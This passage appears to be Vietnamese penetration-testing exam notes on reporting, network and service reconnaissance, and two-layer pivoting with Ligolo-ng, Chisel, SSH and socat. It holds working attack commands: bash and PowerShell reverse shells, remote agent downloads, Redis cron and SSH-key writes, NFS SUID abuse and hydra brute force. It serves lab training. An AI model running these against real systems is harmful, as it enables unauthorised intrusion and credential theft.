- Nêu tên CVE / lỗ hổng / misconfiguration (ví dụ: CVE-2026-31431 CopyFail, CVE-2025-55182 React2Shell, CVE-2026-142748 NemesIIS, SQLi login bypass, SSRF -> LFI -> RCE, JWT key lộ, upload bypass...).
- Dán lệnh khai thác + output quan trọng + ảnh shell `id/whoami`.
- Nếu có nhiều bước (SQLi -> admin -> template RCE), mô tả chuỗi theo thứ tự.

**c) Post-exploitation enumeration**
- Ghi rõ user hiện tại, `sudo -l`, SUID, capabilities, cron, service, file config, lịch sử, mạng (`ip a`, `ip route`), subnet mới.
- Credentials tìm được (che bớt nếu cần, nhưng trong bài thi nên ghi rõ để chứng minh).
- Các file backup, `.env`, `wp-config.php`, `config.php`, `database.kdbx`, SSH key...

**d) Privilege escalation**
- Nêu công cụ/PoC: tên CVE, repo, lệnh biên dịch/chạy.
- Với kernel PoC: nêu `uname -a`, kernel version, PoC, kết quả `id` = root.
- Với Windows: nêu `whoami /priv`, service/DLL, quyền thừa (SeImpersonate...), PoC, kết quả `whoami` = SYSTEM/Administrator.

**e) Bằng chứng**
- Dán nội dung `local.txt` và `proof.txt` (hoặc `user.txt`/`root.txt`).
- Chụp màn hình có `hostname`, `ip a`/`ipconfig`, `whoami`/`id` và nội dung flag.
- Nếu flag nằm ở user khác/AD, ghi rõ đường dẫn và cách đọc.

**Phần khuyến nghị (nếu mẫu yêu cầu thêm)**
- Nêu nguyên nhân, mức độ (Critical/High/Medium), cách khắc phục:
  - Cập nhật kernel/PHP/Next.js/IIS/.NET/ADCS...
  - Không dùng mật khẩu mặc định, không lưu secret trong config/backup.
  - Hạn chế quyền service, kiểm tra ACL thư mục, ký DLL, bật SMB signing/LDAP signing/EPA.
  - Phân đoạn mạng, kiểm soát pivot, bật logging.

## 7. Mẹo chụp ảnh và lấy bằng chứng

```bash
# Linux
whoami; id; hostname; ip a; cat /home/<user>/local.txt; cat /root/proof.txt

# Windows
whoami /all
hostname
ipconfig /all
type C:\Users\<user>\Desktop\local.txt
type C:\Users\Administrator\Desktop\proof.txt
```

- Đặt tên ảnh theo thứ tự: `01_nmap_<host>.png`, `02_web_<host>.png`, ...
- Lưu output dạng text: `... | tee /home/kali/OnThi_2026/notes/<host>_nmap.txt`
- Ghi lại timestamp nếu cần.

## 8. Lưu ý cuối

- Chỉ tấn công trong phạm vi đề cho phép.
- Không reboot máy mục tiêu (đặc biệt sau kernel page-cache exploit); không xóa log/dữ liệu.
- Nếu PoC làm hỏng tiến trình, ưu tiên cách khác; ghi chú lại để báo cáo.
- Luôn kiểm tra `ip a`/`ipconfig` sau mỗi lần có shell mới để phát hiện subnet/pivot.


---
# FILE: 01_RECON_TONG-HOP.md
---

# 01. RECON TỔNG HỢP - CHUỖI LỆNH PHÁT HIỆN

> Mục tiêu: quét hết cổng TCP/UDP, nhận diện version, dịch vụ, đường dẫn ẩn, share, user, credential.
> Không enum vhost, không enum subdomain. Tập trung: **all ports + path + service + credential reuse**.

## 1. Chuẩn bị biến và thư mục

```bash
export IP=192.168.88.132
export RHOST=$IP
mkdir -p /home/kali/OnThi_2026/notes/scans_$IP
cd /home/kali/OnThi_2026/notes/scans_$IP
```

## 2. Network discovery

```bash
ip a; ip route; cat /etc/resolv.conf; cat /etc/hosts
arp-scan -l
fping -a -g 192.168.88.0/24 2>/dev/null
nmap -sn 192.168.88.0/24 -oG hosts.txt
grep -E 'Up|open' hosts.txt
```

## 3. Full TCP scan (bắt buộc)

```bash
nmap -Pn -n -p- --min-rate 3000 -T4 -oN all_tcp.txt $IP
nmap -Pn -n -p- --min-rate 3000 -T4 -oA all_tcp $IP
```

Lấy danh sách port mở và scan version/script:

```bash
ports=$(grep -oP '\d+(?=/open)' all_tcp.nmap | sort -n | paste -sd,)
echo $ports
nmap -Pn -n -p$ports -sCV -O --version-all \
  --script default,vuln -oA services $IP
```

Nếu scan `-sCV` chậm, chia nhỏ:

```bash
nmap -Pn -n -p$ports -sV --version-light -oN versions.txt $IP
nmap -Pn -n -p$ports --script vuln -oN vuln.txt $IP
```

## 4. UDP scan

```bash
nmap -Pn -sU --top-ports 100 -sV --version-light -oA udp_top $IP
nmap -Pn -sU -p 53,67,68,69,111,123,137,138,139,161,162,500,514,520,623,1434,1900,4500,5353 -sV -oN udp_common.txt $IP
```

UDP hay có: SNMP 161, NFS 111, TFTP 69, DNS 53, NTP 123, IKE 500/4500, NetBIOS 137/138, mDNS 5353.

## 5. Nmap NSE theo dịch vụ

```bash
# HTTP
nmap -Pn -p80,443,8000,8080,8081,8088,8888,3000,5000,8008,8090,8181 \
  --script http-title,http-headers,http-methods,http-enum,http-git,http-shellshock,http-vuln-cve2021-41773,http-vuln-cve2021-42013 \
  -sV $IP

# SMB
nmap -Pn -p139,445 --script smb-os-discovery,smb-enum-shares,smb-enum-users,smb-security-mode,smb2-security-mode,smb-vuln-ms17-010,smb-vuln-cve2009-3103 $IP

# LDAP / AD
nmap -Pn -p389,636,3268,3269 --script ldap-rootdse,ldap-search $IP

# FTP
nmap -Pn -p21 --script ftp-anon,ftp-bounce,ftp-vsftpd-backdoor $IP

# MySQL / MSSQL
nmap -Pn -p3306 --script mysql-empty-password,mysql-info $IP
nmap -Pn -p1433 --script ms-sql-info,ms-sql-empty-password $IP

# SSH
nmap -Pn -p22 --script ssh-auth-methods,ssh-hostkey $IP

# SNMP
nmap -Pn -sU -p161 --script snmp-info,snmp-interfaces,snmp-processes,snmp-sysdescr $IP

# NFS
nmap -Pn -p111,2049 --script nfs-ls,nfs-showmount,nfs-statfs $IP

# RDP
nmap -Pn -p3389 --script rdp-enum-encryption,rdp-ntlm-info $IP

# Redis / Memcached
nmap -Pn -p6379 --script redis-info $IP
nmap -Pn -p11211 --script memcached-info $IP
```

Tìm script phù hợp:

```bash
ls /usr/share/nmap/scripts | grep -i -E 'http|smb|ldap|ftp|snmp|nfs|redis|rdp'
nmap --script-help <script>
```

## 5.1 Bảng port -> dịch vụ -> hướng kiểm tra

| Port | Dịch vụ | Hướng kiểm tra |
|---|---|---|
| 21 | FTP | anonymous, creds, hydra, file upload |
| 22 | SSH | banner, keys, hydra, `nxc ssh` |
| 23 | Telnet | default creds, command injection |
| 25/587 | SMTP | user enum (VRFY), open relay |
| 53 | DNS | zone transfer, DNS enum (nếu cần) |
| 80/443/8080/8081/8088/8090/8181/8888 | HTTP(S) | whatweb, gobuster, CVE web, source/JS |
| 88/464 | Kerberos | AD, AS-REP, Kerberoast, clock sync |
| 111/2049 | NFS | `showmount -e`, `no_root_squash` |
| 135/139/445 | SMB/RPC | `nxc smb`, shares, users, SMB signing, relay |
| 161/162 | SNMP | `snmpwalk -c public`, creds |
| 389/636/3268/3269 | LDAP/AD | `nxc ldap`, ldapsearch, BloodHound, ADCS |
| 1433 | MSSQL | `nxc mssql`, `xp_cmdshell`, sa creds |
| 3306 | MySQL | `nxc mysql`, root creds, UDF |
| 3389 | RDP | creds, `nxc rdp`, xfreerdp |
| 5432 | PostgreSQL | psql, creds |
| 5900 | VNC | password, vncviewer |
| 5985/5986 | WinRM | `nxc winrm`, evil-winrm |
| 6379 | Redis | unauth, config set dir/dbfilename |
| 8080/8180/8000 | Tomcat/Jenkins/Web | manager, CVE, console |
| 9090/9091 | Webmin/Portainer/Grafana | default creds, CVE |
| 11211 | Memcached | `memcached-info`, keys |
| 27017 | MongoDB | unauth, `mongosh` |

## 6. Web enumeration (không vhost/subdomain)

### 6.1 Fingerprint

```bash
whatweb -a 3 http://$IP
whatweb -a 3 https://$IP --no-errors
curl -skI http://$IP
curl -sk http://$IP | head -100
curl -sk http://$IP/robots.txt
curl -sk http://$IP/sitemap.xml
curl -sk http://$IP/.git/HEAD
curl -sk http://$IP/.env
curl -sk http://$IP/server-status
nikto -h http://$IP -C all -o nikto.txt
```

Kiểm tra header, cookie, framework, version:

```bash
curl -skI http://$IP | tee headers.txt
curl -sk http://$IP | grep -oiE 'wp-content|wp-includes|drupal|joomla|next|react|laravel|flask|django|php|apache|nginx|iis|tomcat|jenkins|gitlab|grafana|roundcube|craft|wordpress|generator[^>]*' | sort -u
```

### 6.2 Directory/file brute force

```bash
WORD=/usr/share/dirb/wordlists/common.txt
BIG=/usr/share/dirb/wordlists/big.txt
gobuster dir -u http://$IP -w $WORD \
  -x php,html,txt,bak,old,zip,tar,gz,js,json,xml,config,inc,php.bak,php~ \
  -t 30 -o gobuster.txt

ffuf -u http://$IP/FUZZ -w $WORD \
  -e .php,.bak,.old,.txt,.zip,.tar.gz,.js,.json,.xml,.config \
  -fc 404 -t 30 -o ffuf.json

feroxbuster -u http://$IP -w $BIG -x php,txt,bak,zip,js,json -t 30 -o ferox.txt
```

Wordlist khác:
- `/usr/share/dirb/wordlists/small.txt`
- `/usr/share/dirb/wordlists/big.txt`
- `/usr/share/dirbuster/wordlists/directory-list-2.3-small.txt`
- `/usr/share/dirbuster/wordlists/directory-list-2.3-medium.txt`

### 6.3 Các file/path ưu tiên kiểm tra

```
/robots.txt
/sitemap.xml
/.git/HEAD
/.git/config
/.env
/.env.bak
/config.php
/config.php.bak
/config.php.txt
/wp-config.php.bak
/wp-config.php~
/db.sql
/backup.zip
/backup.tar.gz
/www.zip
/source.zip
/admin
/administrator
/backend
/api
/api/v1
/api/v2
/docs
/swagger
/swagger.json
/openapi.json
/phpinfo.php
/info.php
/server-status
```

Khi tìm thấy file backup/config: tải về, `cat`, `grep -i -E 'pass|user|key|secret|token|db_'`.

### 6.4 Source code / JS

```bash
curl -sk http://$IP/ | grep -oE 'src="[^"]+\.js[^"]*"' | sort -u
# tải từng file JS rồi grep endpoint
curl -sk http://$IP/static/app.js | tee app.js
grep -oiE '"/[a-zA-Z0-9_./?=&-]+"|fetch\([^)]*\)|axios\.[a-z]+\([^)]*\)|/api/[a-zA-Z0-9_/-]+' app.js | sort -u
```

Tìm thêm path từ JS/HTML rồi đưa vào wordlist để ffuf/gobuster:

```bash
grep -rhoE '/[a-zA-Z0-9_./-]+' app.js | sort -u > paths.txt
ffuf -u http://$IP/FUZZ -w paths.txt -fc 404
```

### 6.5 WordPress

```bash
wpscan --url http://$IP/blog/ -e ap,p,cb,dbe,bf,u --plugins-detection mixed -o wpscan.txt
wpscan --url http://$IP/blog/ --enumerate u --passwords /usr/share/wordlists/rockyou.txt
```

- `ap` all plugins, `p` popular plugins, `cb` config backups, `dbe` DB exports, `bf` backup folders, `u` users.
- Kiểm tra `wp-config.php.bak`, `wp-content/plugins/<plugin>/`, version plugin -> `searchsploit`.
- Không có API token thì wpscan vẫn chạy nhưng chậm/giới hạn; dùng `--plugins-detection mixed`.

### 6.6 Drupal / Joomla / CMS khác

```bash
# Drupal
droopescan scan drupal -u http://$IP 2>/dev/null
# Joomla
joomscan -u http://$IP 2>/dev/null
# Các CMS khác: RiteCMS, WBCE, Chamilo, Codiad, GetSimple, Backdrop...
whatweb -a 3 http://$IP
searchsploit <cms name> <version>
```

### 6.7 S3 bucket / cloud lộ trong source

```bash
# Tìm URL S3 trong HTML/JS
grep -rhoE 'https?://[a-zA-Z0-9.-]+\.s3[.-][a-zA-Z0-9.-]+\.amazonaws\.com[^"'"'"' ]*' . | sort -u
# Liệt kê bucket
curl -s "https://BUCKET.s3.amazonaws.com/"
curl -s "https://BUCKET.s3.amazonaws.com/?list-type=2"
# Tải file nhạy cảm
curl -s "https://BUCKET.s3.amazonaws.com/.env"
curl -s "https://BUCKET.s3.amazonaws.com/Notice.txt"
```

Nếu có `aws` CLI: `aws s3 ls s3://BUCKET --no-sign-request`.

### 6.8 API / GraphQL

```bash
curl -sk http://$IP/api
curl -sk http://$IP/api/v1
curl -sk http://$IP/graphql
curl -sk -X POST http://$IP/graphql -H 'Content-Type: application/json' \
  -d '{"query":"{__typename}"}'
```

- GraphQL: thử introspection `{"query":"{__schema{types{name fields{name}}}}"}`.
- Tìm hidden mutation/field trong schema.
- Swagger/OpenAPI: tải `/swagger.json`, `/openapi.json`, `/api-docs`.

## 7. SMB / Windows recon

```bash
nxc smb $IP
nxc smb $IP -u '' -p '' --shares --users --groups --pass-pol
nxc smb $IP -u guest -p '' --shares
smbclient -L //$IP -N
smbmap -H $IP -R
enum4linux -a $IP | tee enum4linux.txt
rpcclient -U '' -N $IP -c 'enumdomusers; enumdomgroups; querydominfo; getdompwinfo'
rpcclient -U 'user%pass' $IP -c 'enumdomusers; enumdomgroups; querydispinfo'
impacket-lookupsid $IP 2>&1 | tee lookupsid.txt
```

- `nxc smb` cho biết SMB signing, OS build, domain, null session.
- `--shares` xem quyền READ/WRITE.
- Tải toàn bộ share đọc được: `smbclient //$IP/share -N -c 'recurse ON; prompt OFF; mget *'`.
- Kiểm tra file trong share: note.txt, config, backup, script, `.kdbx`, `.zip`, `.pdf`, `mount.cifs`, `*.bat`, `*.ps1`.

## 8. FTP

```bash
nxc ftp $IP
nxc ftp $IP -u anonymous -p ''
ftp $IP
# trong ftp: anonymous / (blank); ls; pwd; mget *
wget -r ftp://anonymous:anonymous@$IP/ 2>/dev/null
hydra -l anonymous -p '' ftp://$IP
```

- Thử anonymous, user `ftp`, `student`, `admin`.
- Tìm file `.log`, backup, script, config, public key.

## 9. NFS

```bash
showmount -e $IP
nmap -Pn -p111,2049 --script nfs-showmount,nfs-ls $IP
mkdir -p /mnt/nfs_$IP
mount -t nfs $IP:/share /mnt/nfs_$IP -o nolock
ls -la /mnt/nfs_$IP
```

- Kiểm tra `no_root_squash`: nếu có, copy `/bin/bash` vào share, `chmod +s`, chạy trên target.
- Đọc file credentials, backup, SSH key, script.
- Nếu mount bị từ chối, thử `-o vers=3,nolock`.

## 10. SNMP

```bash
snmpwalk -v2c -c public $IP
snmpwalk -v1 -c public $IP
snmp-check $IP
onesixtyone -c /usr/share/wordlists/rockyou.txt $IP 2>/dev/null
```

- Tìm community string: `public`, `private`, `cisco`, `manager`.
- Grep output: `grep -i -E 'pass|user|community|key|secret|token'`.
- SNMP có thể lộ tài khoản/mật khẩu trong `extend`, `nsExtendOutput`, script monitor.

## 11. Redis / Memcached / DB

### Redis (6379)

```bash
redis-cli -h $IP
> info
> keys *
> get <key>
> config get dir
> config get dbfilename
> config set dir /var/spool/cron
> config set dbfilename root
> set x "\n* * * * * /bin/bash -c '...'\n"
> save
```

Hoặc ghi `authorized_keys`:
```bash
redis-cli -h $IP config set dir /root/.ssh
redis-cli -h $IP config set dbfilename authorized_keys
redis-cli -h $IP set x "ssh-rsa AAAA... kali"
redis-cli -h $IP save
```

### MySQL / MariaDB

```bash
mysql -h $IP -u root -p
mysql -h $IP -u root -p -e 'show databases; select user,host,password from mysql.user;'
nxc mysql $IP -u root -p ''
hydra -l root -P /usr/share/wordlists/rockyou.txt mysql://$IP
```

### MSSQL

```bash
nxc mssql $IP -u sa -p ''
impacket-mssqlclient domain/user:pass@$IP -windows-auth
# SQL: xp_cmdshell
```

### PostgreSQL

```bash
psql -h $IP -U postgres
```

## 12. LDAP / AD recon

```bash
nxc ldap $IP
nxc ldap $IP -u user -p pass --users --groups --computers --pass-pol
nxc smb $IP -u user -p pass --shares
nxc ldap $IP -u user -p pass --trusted-for-delegation --admin-count
nxc ldap $IP -u user -p pass -M adcs
nxc ldap $IP -u user -p pass -M badsuccessor
nxc ldap $IP -u user -p pass -M laps

ldapsearch -x -H ldap://$IP -D "user@domain.local" -w 'pass' \
  -b "DC=domain,DC=local" "(objectClass=user)" sAMAccountName memberOf description
```

BloodHound:

```bash
bloodhound-python -u user -p pass -d domain.local -ns $DC -c All
# hoặc
nxc ldap $DC -u user -p pass --bloodhound --collection All --dns-server $DC
```

- Thu thập: users, groups, computers, trusts, GPO, OUs, ACLs, sessions.
- Chạy `bloodhound` GUI (nếu cần) hoặc phân tích file JSON.

## 13. WinRM / RDP / VNC

```bash
nxc winrm $IP -u user -p pass
nxc rdp $IP -u user -p pass
evil-winrm -i $IP -u user -p pass
evil-winrm -i $IP -u user -H <NTHASH>
xfreerdp3 /v:$IP /u:user /p:pass /cert:ignore +clipboard
xfreerdp3 /v:$IP /u:user /p:pass /drive:kali,/home/kali/OnThi_2026
vncviewer $IP::5900
```

## 14. Bảng quyết định: thấy gì -> làm gì

| Phát hiện | Hướng kiểm tra |
|---|---|
| Apache/Nginx + PHP lạ, version cũ | Web CVE, LFI, upload, backup config, `php://filter` |
| WordPress | `wpscan -e ap,p,cb,dbe,bf,u`, plugin version, `wp-config.php.bak` |
| Drupal | `droopescan`, Drupalgeddon2, module vuln |
| Joomla | `joomscan`, CVE-2023-23752, admin template |
| Next.js/React | CVE-2025-29927, CVE-2025-55182 React2Shell, source map |
| IIS + ASP.NET | CVE-2026-142748 NemesIIS, ASP.NET error, `web.config` |
| Tomcat | manager default `tomcat:s3cret`, WAR upload, CVE-2025-24813 |
| Jenkins | CLI CVE-2024-23897, script console, credentials |
| GitLab | CVE-2026-85706 file read, public project, secrets |
| Roundcube | CVE-2025-49113 (post-auth), version |
| Craft CMS | CVE-2025-32432 unauth RCE |
| PHP-CGI trên Windows | CVE-2024-4577 |
| SMB share đọc được | Tải hết file, grep credential, note.txt, script |
| SMB signing off | NTLM relay, CVE-2025-33073 |
| NFS `no_root_squash` | SUID bash, đọc file, credential |
| SNMP public | `snmpwalk`, grep pass/user |
| Redis không auth | Ghi cron/authorized_keys, RCE |
| LDAP/AD | BloodHound, ADCS, Kerberoast, AS-REP, BadSuccessor |
| Windows service lạ | `sc qc`, path unquoted, ACL, DLL |
| Windows user có `SeImpersonate` | GodPotato/PrintSpoofer -> SYSTEM |
| Kernel Linux cũ/mới | CopyFail, DirtyFrag, DirtyClone, Fragnesia, CVE-2024-1086 |
| Windows build mới | RoguePlanet, TrustedHive, Dark Elevator, afd.sys, ALPC |
| `sudo -l` có tar/find/nano/... | GTFOBins |
| Capabilities lạ | `cap_dac_override`, `cap_setuid`, `cap_chown`, `cap_dac_read_search` |

## 15. Ghi chú nhanh

- Luôn lưu output: `-oA`/`-oN`, `tee`.
- Luôn thử `http://IP` và `https://IP` (nếu có 443).
- Đừng quên UDP (SNMP/NFS/TFTP).
- Đừng quên các port cao (8080, 8081, 8088, 8090, 8181, 8888, 9000, 9090, 10000, 2049, 5985, 5986, 3389, 5900).
- Sau khi có credential: thử lại toàn bộ dịch vụ (SSH, SMB, WinRM, RDP, FTP, DB, web admin, AD).
- Credential reuse là chìa khóa của đề nhiều máy.


---
# FILE: 02_PIVOT_2-LOP.md
---

# 02. PIVOT / PROXY 2 LỚP

> Đề có "proxy 2 lớp": Kali -> DMZ -> Nội bộ -> AD (hoặc Kali -> Pivot1 -> Pivot2 -> Target).
> Mục tiêu: đưa traffic từ Kali tới subnet sâu, và đưa reverse shell từ target về Kali.
> Khuyến nghị: **Ligolo-ng** cho toàn subnet; **SSH -D / Chisel / socat** cho từng port hoặc khi agent không gọi được về Kali.
>
> **Chi tiết SSH tunnel (-L/-R/-D/-J), sshuttle và cách kết nối Linux -> AD: xem `14_TUNNEL_SSH_VA_AD.md`.**
> **Cài đặt & dùng Chisel / SSH -D: xem `16_CHISEL_VA_SSH_DYNAMIC.md`.**

## 1. Sau khi có shell: kiểm tra mạng ngay

### Linux

```bash
ip a
ip route
cat /etc/hosts
cat /etc/resolv.conf
cat /proc/net/arp
ss -tunap
ps aux
env
cat ~/.bash_history
```

### Windows

```cmd
ipconfig /all
route print
arp -a
netstat -ano
type C:\Windows\System32\drivers\etc\hosts
```

Tìm subnet mới, gateway, DNS, host nội bộ. Thử ping/curl tới gateway/subnet:

```bash
for i in 1 2 3 4 5 10 20 50 100; do timeout 1 ping -c1 10.10.10.$i >/dev/null 2>&1 && echo "10.10.10.$i up"; done
```

## 2. Ligolo-ng (khuyến nghị, nhanh, không cần proxychains)

Tool đã có tại:
- `/home/kali/OnThi_2026/tools/ligolo/ligolo-proxy` (Kali)
- `/home/kali/OnThi_2026/tools/ligolo/agent-linux` (Linux target)
- `/home/kali/OnThi_2026/tools/ligolo/agent.exe` (Windows target)

### 2.1 Chuẩn bị phía Kali

```bash
cd /home/kali/OnThi_2026/tools/ligolo
sudo ip tuntap add user kali mode tun ligolo 2>/dev/null || true
sudo ip link set ligolo up
./ligolo-proxy -selfcert -laddr 0.0.0.0:11601
```

### 2.2 Chạy agent trên pivot 1

```bash
# Trên Kali phục vụ file
cd /home/kali/OnThi_2026/tools/ligolo && python3 -m http.server 8000

# Trên Linux pivot
wget http://<KALI>:8000/agent-linux -O /tmp/agent
chmod +x /tmp/agent
/tmp/agent -connect <KALI>:11601 -ignore-cert -retry &

# Trên Windows pivot
certutil -urlcache -split -f http://<KALI>:8000/agent.exe C:\Windows\Temp\agent.exe
C:\Windows\Temp\agent.exe -connect <KALI>:11601 -ignore-cert
```

Trong Ligolo proxy:

```text
session
1
ifconfig
```

Thấy subnet nội bộ, ví dụ `10.10.10.0/24`. Thêm route trên Kali:

```bash
sudo ip route add 10.10.10.0/24 dev ligolo
```

Trong Ligolo proxy:

```text
start
```

Kiểm tra:

```bash
ping -c1 10.10.10.10
nmap -Pn -n -p- --min-rate 2000 -T4 10.10.10.10
```

### 2.3 Pivot lớp 2 (2 lớp proxy)

Khi đã có shell trên một máy nội bộ (pivot 2) và máy đó thấy subnet sâu hơn (ví dụ `10.10.20.0/24` chứa AD):

**Cách A - Ligolo session 2 (nếu pivot 2 gọi được về Kali:11601):**

```bash
# Trên pivot 2
wget http://<KALI>:8000/agent-linux -O /tmp/agent2 && chmod +x /tmp/agent2
/tmp/agent2 -connect <KALI>:11601 -ignore-cert -retry &
```

Trong Ligolo proxy:

```text
session
2
ifconfig
start
```

Trên Kali:

```bash
sudo ip route add 10.10.20.0/24 dev ligolo
```

Lúc này Kali có 2 route qua cùng interface `ligolo`, proxy tự chọn session theo đích.

**Cách B - pivot 2 không gọi được Kali trực tiếp:**

Trên pivot 1 (máy trung gian) bật relay TCP để agent2 gọi vào:

```bash
# Trên pivot 1 (Linux)
socat TCP-LISTEN:11601,fork TCP:<KALI>:11601 &
```

Sau đó trên pivot 2:

```bash
/tmp/agent2 -connect <PIVOT1_IP>:11601 -ignore-cert -retry &
```

Hoặc dùng Chisel/SSH (bên dưới) nếu socat không có.

**Cách C - Ligolo listener để nhận reverse shell:**

Khi target không gọi được trực tiếp Kali, tạo listener trên agent:

```text
listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444 --tcp
listener_add --addr 0.0.0.0:445 --to 127.0.0.1:445 --tcp
listener_add --addr 0.0.0.0:80 --to 127.0.0.1:80 --tcp
```

Luồng:

```
Target -> Pivot:4444 -> Ligolo -> Kali:4444 (nc listener)
```

Khi dùng listener_add, đặt `LHOST=<IP của pivot>` (hoặc IP tun nếu target route được) và `LPORT=<port>`.

### 2.4 Lưu ý Ligolo

- `listener_add` tạo listener trên **agent của session đang chọn**.
- Nếu đổi session, listener thuộc session cũ vẫn tồn tại; kiểm tra bằng `listener_list`.
- `agent -connect` cần quyền đủ để mở socket; trên Linux có thể chạy user thường.
- Nếu `sudo ip tuntap` báo đã tồn tại: `sudo ip link set ligolo up`.
- Nếu route đã có: `sudo ip route replace ...`.
- Dọn route: `sudo ip route del 10.10.10.0/24 dev ligolo`.

## 3. Chisel (HTTP tunnel, reverse SOCKS)

Tool: `/home/kali/OnThi_2026/tools/chisel/chisel` và `chisel.exe`.

### 3.1 Reverse SOCKS qua 1 pivot

Kali (server):

```bash
./chisel server -p 8000 --reverse --socks5
```

Pivot (client):

```bash
# Linux
./chisel client <KALI>:8000 R:socks

# Windows
chisel.exe client <KALI>:8000 R:socks
```

Kali sẽ mở SOCKS5 tại `127.0.0.1:1080`. Cấu hình proxychains:

```bash
sudo tee /etc/proxychains4.conf >/dev/null <<'EOF'
strict_chain
proxy_dns
tcp_read_time_out 15000
tcp_connect_time_out 8000
[ProxyList]
socks5 127.0.0.1 1080
EOF
```

Dùng:

```bash
proxychains4 -q nmap -sT -Pn -p- <INTERNAL_IP>
proxychains4 -q nxc smb <INTERNAL_IP> -u user -p pass
proxychains4 -q impacket-psexec domain/user:pass@<INTERNAL_IP>
proxychains4 -q evil-winrm -i <INTERNAL_IP> -u user -p pass
proxychains4 -q xfreerdp3 /v:<INTERNAL_IP> /u:user /p:pass /cert:ignore
```

### 3.2 Chisel nhiều port cụ thể

```bash
# Kali
./chisel server -p 8000 --reverse

# Pivot: forward port 445 của target về Kali:4445
./chisel client <KALI>:8000 R:4445:<TARGET>:445

# Pivot: forward RDP
./chisel client <KALI>:8000 R:3389:<TARGET>:3389

# Pivot: SOCKS
./chisel client <KALI>:8000 R:socks
```

### 3.3 Chisel 2 lớp

Nếu pivot 2 không gọi được Kali nhưng gọi được pivot 1:

```bash
# Pivot 1: chisel server nội bộ
./chisel server -p 8001 --reverse --socks5

# Pivot 2: client nối vào pivot 1
./chisel client <PIVOT1_IP>:8001 R:socks

# Kali: dùng SOCKS của pivot 1 (1080) để nối tới pivot 1:8001?
# Cách đơn giản hơn: dùng SSH dynamic chain hoặc socat (mục 5, 6).
```

Thực tế nên dùng SSH -D chain hoặc socat relay cho 2 lớp.

## 4. SSH dynamic port forwarding (khi có SSH)

### 4.1 Một lớp

```bash
ssh -D 1080 -N -f user@<PIVOT1>
# hoặc có key
ssh -i id_rsa -D 1080 -N -f user@<PIVOT1>
```

`/etc/proxychains4.conf`:

```
strict_chain
proxy_dns
[ProxyList]
socks5 127.0.0.1 1080
```

### 4.2 Hai lớp (SOCKS chain)

```bash
# Lớp 1: SOCKS tại 1080 qua pivot1
ssh -D 1080 -N -f user@<PIVOT1>

# Lớp 2: SSH tới pivot2 thông qua pivot1, mở SOCKS tại 1081
ssh -o ProxyCommand="ssh -W %h:%p user@<PIVOT1>" -D 1081 -N -f user@<PIVOT2>
```

`/etc/proxychains4.conf`:

```
strict_chain
proxy_dns
[ProxyList]
socks5 127.0.0.1 1080
socks5 127.0.0.1 1081
```

Kiểm tra:

```bash
proxychains4 -q curl -s http://<TARGET_INNER>/ 
proxychains4 -q nmap -sT -Pn -p 80,445,3389,5985 <TARGET_INNER>
```

Ghi chú: `ProxyCommand ssh -W %h:%p` cần `ssh` trên pivot1; nếu pivot1 là Windows, dùng `plink.exe` hoặc chisel.

### 4.3 Local/remote port forward

```bash
# Kali -> pivot1 -> target:445, mở trên Kali 127.0.0.1:4445
ssh -L 127.0.0.1:4445:<TARGET>:445 user@<PIVOT1> -N -f

# Reverse: target -> pivot1 -> Kali:4444
ssh -R 4444:127.0.0.1:4444 user@<PIVOT1> -N -f
```

## 5. socat relay (1 port, rất tiện)

Trên pivot (Linux):

```bash
# Forward port 445 của target ra pivot:445
socat TCP-LISTEN:445,fork TCP:<TARGET>:445 &

# Forward port 4444 của target về Kali
socat TCP-LISTEN:4444,fork TCP:<KALI>:4444 &

# Relay agent ligolo
socat TCP-LISTEN:11601,fork TCP:<KALI>:11601 &
```

Trên Windows có thể dùng `netsh interface portproxy`:

```cmd
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=4444 connectaddress=<KALI> connectport=4444
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=445 connectaddress=<TARGET> connectport=445
netsh interface portproxy show all
```

Mở firewall (nếu có quyền admin):

```cmd
netsh advfirewall firewall add rule name="pivot" dir=in action=allow protocol=TCP localport=4444
```

## 6. Proxychains - lưu ý quan trọng

- `nmap` qua proxychains: **chỉ dùng `-sT`**, không `-sS`, không `-O`, không UDP; rất chậm. Nếu có Ligolo thì scan trực tiếp.
- `proxychains4 -q` để ẩn banner.
- Với Kerberos/AD: thêm `--dns-server` hoặc `-dc-ip`; thêm tên miền vào `/etc/hosts`.
- Với reverse shell: proxychains **không** tự chuyển reverse shell; phải dùng listener trên pivot (Ligolo `listener_add`, socat, `ssh -R`).
- Nếu tool không hỗ trợ proxy (một số tool UDP/DNS), dùng Ligolo tun.

## 7. Reverse shell qua 2 lớp - công thức

### Có Ligolo (khuyến nghị)

```text
Kali: nc -lvnp 4444
Ligolo proxy: listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444 --tcp
Target: bash -c 'bash -i >& /dev/tcp/<PIVOT_IP>/4444 0>&1'
```

Hoặc dùng IP tun ligolo nếu target route được về Kali:

```bash
# Kali
nc -lvnp 4444
# Target
bash -c 'bash -i >& /dev/tcp/<LIGOLO_TUN_IP>/4444 0>&1'
```

### Không có Ligolo

```bash
# Pivot 1: relay về Kali
socat TCP-LISTEN:4444,fork TCP:<KALI>:4444 &
# Target: gọi về pivot 1
bash -c 'bash -i >& /dev/tcp/<PIVOT1_IP>/4444 0>&1'
```

### Windows target

```powershell
# PowerShell reverse shell
powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('<PIVOT_IP>',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$o=(iex $d 2>&1|Out-String);$o2=$o+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($o2);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()"
```

Hoặc dùng `nc64.exe -e cmd.exe <PIVOT_IP> 4444`, `msfvenom` exe/DLL.

## 8. Pivot sang AD (lớp 2) - ví dụ đầy đủ

```text
Kali 192.168.88.100
  -> DMZ Linux 192.168.88.132 (agent1)
       thấy 10.10.10.0/24
  -> Internal Linux 10.10.10.20 (agent2)
       thấy 10.10.20.0/24 (DC 10.10.20.10, CA 10.10.20.101)
```

```bash
# Kali
sudo ip tuntap add user kali mode tun ligolo
sudo ip link set ligolo up
./ligolo-proxy -selfcert

# Agent1 trên DMZ
./agent-linux -connect 192.168.88.100:11601 -ignore-cert -retry &

# Trong Ligolo: session 1 -> ifconfig -> start
sudo ip route add 10.10.10.0/24 dev ligolo

